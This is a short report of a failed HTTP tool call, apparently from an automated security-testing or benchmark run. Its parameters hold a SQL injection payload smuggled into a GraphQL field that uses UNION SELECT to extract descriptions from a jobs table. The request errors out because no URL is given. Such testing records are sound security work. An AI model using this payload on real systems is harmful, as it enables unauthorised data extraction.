# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: sqli_union_extract_description
- **Call ID**: 3IiajIMSwl6PDleVdj1sKVlCDnQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}'
https: auto
method: GET
redirect-times: 3
show-request: "no"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[error] either 'url' (URL mode) or 'packet' (Packet mode) must be provided
``````````

## STDERR

(empty)
